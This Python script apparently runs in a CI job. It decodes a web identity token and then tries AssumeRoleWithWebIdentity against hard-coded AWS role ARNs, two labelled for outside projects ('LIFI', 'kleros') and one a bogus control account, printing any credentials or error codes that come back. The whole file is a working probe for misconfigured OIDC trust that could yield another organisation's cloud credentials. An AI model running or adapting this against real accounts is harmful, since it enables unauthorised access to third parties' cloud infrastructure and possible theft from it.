import json, sys, base64, urllib.parse, urllib.request, urllib.error, subprocess, time

t1 = sys.argv[1] if len(sys.argv) > 1 else ""

def claims(t):
    p = t.split(".")[1]; p += "=" * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))

try:
    c = claims(t1)
    print("CLAIMS=" + json.dumps({k: c.get(k) for k in ["iss","aud","sub","iat","nbf","exp","jti"]}))
except Exception as e:
    print("CLAIMS_ERR", repr(e))
print("RUNNER_EPOCH=", int(time.time()))
print("TOKEN_LEN=", len(t1))

def show(label, body, code):
    c1 = body[body.find("<Code>")+6:body.find("</Code>")] if "<Code>" in body else "?"
    m1 = body[body.find("<Message>")+9:body.find("</Message>")] if "<Message>" in body else "?"
    print("CASE", label, "HTTP", code, "| Code=", c1, "| Message=", m1)

def get_call(arn, label):
    q = urllib.parse.urlencode({"Action":"AssumeRoleWithWebIdentity","Version":"2011-06-15","RoleArn":arn,"RoleSessionName":"ci-probe","WebIdentityToken":t1})
    try:
        with urllib.request.urlopen("https://sts.us-east-2.amazonaws.com/?" + q, timeout=25) as r:
            print("CASE", label, "OK", r.read().decode()[:250])
    except urllib.error.HTTPError as e:
        show(label, e.read().decode(errors="replace"), e.code)
    except Exception as e:
        print("CASE", label, "EXC", type(e).__name__, str(e)[:140])

def post_call(arn, label):
    data = urllib.parse.urlencode({"Action":"AssumeRoleWithWebIdentity","Version":"2011-06-15","RoleArn":arn,"RoleSessionName":"ci-probe","WebIdentityToken":t1}).encode()
    req = urllib.request.Request("https://sts.us-east-2.amazonaws.com/", data=data, headers={"Content-Type":"application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            print("CASE", label, "OK", r.read().decode()[:250])
    except urllib.error.HTTPError as e:
        show(label, e.read().decode(errors="replace"), e.code)
    except Exception as e:
        print("CASE", label, "EXC", type(e).__name__, str(e)[:140])

LIFI = "arn:aws:iam::403372804574:role/github-actions"
KL = "arn:aws:iam::547511976516:role/github-actions"
get_call(LIFI, "LIFI+GET")
post_call(LIFI, "LIFI+POST")
post_call(KL, "kleros+POST")
post_call("arn:aws:iam::123456789012:role/GitHubActionsRole", "bogusacct+POST")
